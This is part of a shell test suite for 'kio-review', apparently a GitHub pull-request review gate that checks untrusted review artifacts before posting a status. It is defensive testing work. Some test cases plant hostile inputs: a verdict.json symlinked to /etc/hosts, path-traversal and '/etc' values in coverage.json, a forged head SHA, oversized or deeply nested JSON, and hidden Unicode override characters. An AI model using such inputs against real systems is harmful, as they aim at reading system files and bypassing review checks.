seq 1 300 | awk '{ printf "new/f%d\told/f%d\n", $1, $1 }' >"$st/files.txt"
sed 's/"changed_files": 1/"changed_files": 301/' "$st/pr-7.json" >"$st/x" && mv "$st/x" "$st/pr-7.json"
status renames 0 failure '#7: too many files to check: 301'
printf 'new/a\told/a\nshop/app.kio\t\n' >"$st/files.txt"
sed 's/"changed_files": 301/"changed_files": 2/' "$st/pr-7.json" >"$st/x" && mv "$st/x" "$st/pr-7.json"
status rename-counted 0 success '#7: approved by alice:'
pr "$approved"
printf 'shop/app.kio\n' >"$st/files.txt"
verdict "${rr/true/false}"
status never 0 failure '#7: needs a policy change: + audit: Dir (write)'
# Untrusted bytes: a head that is not the pull request's, a wrong shape, duplicate keys, NaN, not
# UTF-8, too large, nested deep, no file, a symlink.
verdict "${rr/$head/$other}"
status forged-head 1 failure 'not evaluated: kio-review: verdict.json is not for the pull request'"'"'s head'
verdict '{"verdict": "ok", "head_sha": "'$head'", "base_sha": "'$basesha'", "items": ['"$item"'], "approvers": null}'
status ok-with-items 1 failure 'not evaluated: kio-review: verdict.json is not what review.py writes'
verdict '{"verdict": "review_required", "head_sha": "'$head'", "base_sha": "'$basesha'", "items": [{"key": "k", "kind": "k", "what": "w", "approvable": 1}], "approvers": null}'
status not-bool 1 failure 'not evaluated: kio-review: verdict.json is not what review.py writes'
verdict '{"verdict": "ok", "verdict": "review_required", "head_sha": "'$head'", "base_sha": "'$basesha'", "items": [], "approvers": null}'
status duplicate 1 failure 'not evaluated: kio-review: verdict.json is not JSON'
verdict '{"verdict": "ok", "head_sha": "'$head'", "base_sha": "'$basesha'", "items": [], "x": NaN}'
status nan 1 failure 'not evaluated: kio-review: verdict.json is not JSON'
printf '\377' >"$st/art/kio-review/verdict.json"
status not-utf8 1 failure 'not evaluated: kio-review: verdict.json is not JSON'
python3 -I -c 'import sys; open(sys.argv[1], "w").write("[" * 100000 + "]" * 100000)' "$st/art/kio-review/verdict.json"
status deep 1 failure 'not evaluated: kio-review: verdict.json is not JSON'
python3 -I -c 'import sys; open(sys.argv[1], "w").write(sys.argv[2][:-1] + ", " + "\"x\": \"" + "y" * 300000 + "\"}")' "$st/art/kio-review/verdict.json" "$rr"
status huge 1 failure 'not evaluated: kio-review: verdict.json is over 262144 bytes'
rm "$st/art/kio-review/verdict.json"
status missing 1 failure 'not evaluated: kio-review: no verdict.json'
ln -s /etc/hosts "$st/art/kio-review/verdict.json"
status symlink 1 failure 'not evaluated: kio-review: no verdict.json'
rm "$st/art/kio-review/verdict.json"
# The policy's approvers: only they approve (still with write access, not an author, after the run).
verdict "${rr/\"approvers\": null/\"approvers\": [\"bob\"]}"
status not-an-approver 0 pending '#7: waiting for approval:'
verdict "${rr/\"approvers\": null/\"approvers\": [\"bob\", \"alice\"]}"
status an-approver 0 success '#7: approved by alice:'
verdict "${rr/\"approvers\": null/\"approvers\": [\"Alice\"]}"
status approvers-shape 1 failure 'not evaluated: kio-review: verdict.json is not what review.py writes'
# An edit that keeps the base: kio-review.yml skips the run, and the approval stands; a base
# edit re-runs the review, and the status waits for it.
verdict "$rr"
skipped='{"id": 100, "path": ".github/workflows/kio-review.yml", "head_sha": "'$head'", "head_branch": "topic", "head_repository": '"$fork"', "created_at": "2026-12-29T10:10:00Z", "updated_at": "2026-12-29T10:10:01Z", "status": "completed", "conclusion": "skipped", "html_url": "https://github.com/o/r/actions/runs/100"}'
echo "$skipped" >>"$st/runs.txt"
status title-edit 0 success '#7: approved by alice:' ACTION=edited
echo "${skipped//skipped/null}" | sed 's/"id": 100/"id": 101/; s/"completed"/"in_progress"/' >>"$st/runs.txt"
status base-edit 0 pending '#7: kio review is running' ACTION=edited
runs completed '"success"'
# Hidden characters in an item are `?` in the description.
verdict "${rr/+ audit: Dir (write)/+ audit\\u202e: Dir}"
status hidden 0 success '#7: approved by alice: + audit?: Dir'
# A matrix: every kio-review* artifact is read, others are not; one REVIEW REQUIRED makes it pending.
mkdir -p "$st/art/kio-review-a" "$st/art/other"
printf '{"verdict": "ok", "head_sha": "%s", "base_sha": "%s", "items": [], "approvers": null}' $head $basesha >"$st/art/kio-review-a/verdict.json"
scov "" "[]" "[]" true kio-review-a
verdict "$rr"
printf 'kio-review\t300\nkio-review-a\t300\nother\t9\n' >"$st/arts.tsv"
pr '[]'
status matrix 0 pending '#7: waiting for approval: + audit: Dir (write)'
grep -q -- '--name other' "$st/log" && { echo "FAIL status matrix: read other"; fail=1; }
: >"$st/arts.tsv"
status no-artifact 1 failure 'not evaluated: no kio-review artifact'
seq 1 31 | awk '{ printf "kio-review-%d\t9\n", $1 }' >"$st/arts.tsv"
status too-many 1 failure 'not evaluated: 31 kio-review artifacts'
printf 'kio-review\t300\n' >"$st/arts.tsv"
# workflow_run: the pull requests at the run's head; a run for an older head sets failure on it.
wr="EVENT=workflow_run WORKFLOW_PATH=.github/workflows/kio-review.yml PR= ACTION=completed"
status run 0 pending '#7: waiting for approval:' $wr
status run-old-head 1 failure 'not evaluated: no open pull request at this head' $wr HEAD_SHA=$other
[ "$(cat "$st/status-sha")" = $other ] || { echo "FAIL status run-old-head: not on the run's head"; fail=1; }
status run-other-path 1 failure 'not evaluated: run of .github/workflows/evil.yml' $wr WORKFLOW_PATH=.github/workflows/evil.yml
# RT2c: a changed file no job reviews is an item, approvable by label unless the policy says
# never; a file under a job's directory, one a job read, or one every job's unreviewed_ok passes
# is not; coverage.json is checked as verdict.json is.
ok='{"verdict": "ok", "head_sha": "'$head'", "base_sha": "'$basesha'", "items": [], "approvers": null}'
pr '[]'
verdict "$ok"
scov shop '["lib/fmt.kio"]'
printf 'examples/backup/backup.kio\nexamples/backup/backup.grants\nshop/app.kio\nlib/fmt.kio\n' >"$st/files.txt"
nfiles 4
status new-app 0 pending '#7: waiting for approval: not reviewed by any job: examples/backup/backup.grants and 1 more'
# Security review: a nested program's job covers its directory only; a tab in a name is itself.
scov app/src '["app/app.grants", "lib\\tx"]'
printf 'app/src/main.kio\napp/deploy.sh\napp/app.grants\n' >"$st/files.txt"
nfiles 3
status nested 0 pending '#7: waiting for approval: not reviewed by any job: app/deploy.sh'
printf '%s\n' '["lib\u0009x", null]' '["lib\\tx", null]' >"$st/files.json"
nfiles 2
status tab-name 0 pending '#7: waiting for approval: not reviewed by any job: lib?x'
grep -q more "$st/status.json" && { echo "FAIL status tab-name: the covered name listed"; fail=1; }
rm "$st/files.json"
printf '%s\n' "[\"lib"$'\xc2\x85'"x\", null]" >"$st/files.json"
nfiles 1
status nel-name 0 pending '#7: waiting for approval: not reviewed by any job: lib?x'
rm "$st/files.json"
scov shop '["lib/fmt.kio"]'
printf 'examples/backup/backup.kio\nexamples/backup/backup.grants\nshop/app.kio\nlib/fmt.kio\n' >"$st/files.txt"
nfiles 4
pr "$approved"
nfiles 4
printf 'alice\t2026-12-29T10:05:00Z\n' >"$st/events.tsv"
status new-app-approved 0 success '#7: approved by alice: not reviewed by any job: examples/backup/backup.grants; not reviewed by any job: examples/backup/backup.kio'
scov shop '["lib/fmt.kio"]' '[]' false
status new-app-never 0 failure '#7: needs a policy change: not reviewed by any job: examples/backup/backup.grants and 1 more'
pr '[]'
printf 'shop/app.kio\nlib/fmt.kio\n' >"$st/files.txt"
nfiles 2
scov shop '["lib/fmt.kio"]'
status covered 0 success '#7: OK'
printf 'README.md\nshop/app.kio\n' >"$st/files.txt"
status root-file 0 pending '#7: waiting for approval: not reviewed by any job: README.md'
printf 'README.md\ndocs/a/b.txt\nshop/app.kio\n' >"$st/files.txt"
nfiles 3
scov shop '[]' '["*.md", "docs/**"]'
status unreviewed-ok 0 success '#7: OK'
printf 'sub/x.md\nshop/app.kio\n' >"$st/files.txt"
nfiles 2
status unreviewed-ok-root 0 pending '#7: waiting for approval: not reviewed by any job: sub/x.md'
# A rename out of a job's directory: the old name is the job's, the new one no job's.
printf 'new/app.kio\tshop/app.kio\n' >"$st/files.txt"
nfiles 1
status rename-out 0 pending '#7: waiting for approval: not reviewed by any job: new/app.kio'
# A matrix: the directories together; a glob in one job's policy only does not pass a path.
mkdir -p "$st/art/kio-review-a"
printf '%s' "$ok" >"$st/art/kio-review-a/verdict.json"
scov lib '[]' '[]' true kio-review-a
printf 'kio-review\t300\nkio-review-a\t300\n' >"$st/arts.tsv"
printf 'shop/app.kio\nlib/fmt.kio\n' >"$st/files.txt"
nfiles 2
status matrix-covered 0 success '#7: OK'
printf 'README.md\nlib/fmt.kio\n' >"$st/files.txt"
status matrix-one-glob 0 pending '#7: waiting for approval: not reviewed by any job: README.md'
printf 'kio-review\t300\n' >"$st/arts.tsv"
printf 'shop/app.kio\n' >"$st/files.txt"
nfiles 1
# Untrusted coverage.json: none (an older action), another head or base, a bad glob or path, a wrong shape.
rm "$st/art/kio-review/coverage.json"
status no-coverage 1 failure 'not evaluated: kio-review: no coverage.json'
n=0
for c in "s/$head/$other/" "s/$basesha/$other/" 's/"\*\.md"/"a**"/' 's/"shop"/"..\/x"/' 's/"approvable": true/"approvable": 1/' 's/"files": \[\]/"files": ["\/etc"]/'; do
    scov shop '[]' '["*.md"]'
    sed "$c" "$st/art/kio-review/coverage.json" >"$st/x" && mv "$st/x" "$st/art/kio-review/coverage.json"
    n=$((n + 1))
    status "coverage-$n" 1 failure 'not evaluated: kio-review: coverage.json is not what review.py writes'
done
verdict "$rr"
# RV8c: an item inside the envelope is approved without a label; any other still waits for one; a
# never_approve item (review.py leaves it outside) fails; .github/ and coverage items are never.
inside=${item%\}}', "inside_envelope": [2, 5]}'
other_item='{"key": "grant x", "kind": "authority.added", "what": "+ x: Dir (read)", "approvable": true, "inside_envelope": null}'
env_rr() { verdict '{"verdict": "review_required", "head_sha": "'$head'", "base_sha": "'$basesha'", "items": '"$1"', "approvers": null}'; }
pr '[]'
env_rr "[$inside]"
status envelope 0 success '#7: approved: inside the envelope (policy lines 2, 5)'
env_rr "[$inside, $other_item]"
status envelope-mixed 0 pending '#7: waiting for approval: + x: Dir (read)'
pr "$approved"
printf 'alice\t2026-12-29T10:05:00Z\n' >"$st/events.tsv"
status envelope-mixed-labelled 0 success '#7: approved: inside the envelope (policy lines 2, 5); approved by alice: + x: Dir (read)'
pr '[]'
env_rr "[$inside, ${other_item/true/false}]"
status envelope-never 0 failure '#7: needs a policy change: + x: Dir (read)'
env_rr "[$inside]"
printf 'shop/app.kio\n.github/workflows/kio-review.yml\n' >"$st/files.txt"
nfiles 2
status envelope-github 0 failure '#7: changes .github/: a maintainer merges it by hand'
printf 'shop/app.kio\nREADME.md\n' >"$st/files.txt"
scov shop
status envelope-coverage 0 pending '#7: waiting for approval: not reviewed by any job: README.md'
printf 'shop/app.kio\n' >"$st/files.txt"
nfiles 1
for bad in '[]' '[0]' '"2"' '[2.5]' '[true]'; do
    env_rr "[${item%\}}, \"inside_envelope\": $bad}]"
    status "envelope-bad-$bad" 1 failure 'not evaluated: kio-review: verdict.json is not what review.py writes'
done
verdict "$rr"
# A status the API refuses ends the job in failure.
touch "$st/failpost"
status post-fails 1 none ''
rm "$st/failpost"
# kio-review.yml re-runs on a retarget or reopen.
grep -qF 'types: [opened, synchronize, reopened, edited]' "$here/../../examples/action/kio-review.yml" ||
    { echo "FAIL kio-review.yml: pull_request types"; fail=1; }
grep -qF "if: github.event.action != 'edited' || github.event.changes.base" "$here/../../examples/action/kio-review.yml" ||
    { echo "FAIL kio-review.yml: an edit that keeps the base is reviewed"; fail=1; }
grep -qF "github.event.workflow_run.conclusion != 'skipped'" "$here/../../examples/action/kio-review-comment.yml" ||
    { echo "FAIL kio-review-comment.yml: a skipped run replaces the comment"; fail=1; }

[ $fail = 0 ] && echo "all passed; summaries in $work"
exit $fail
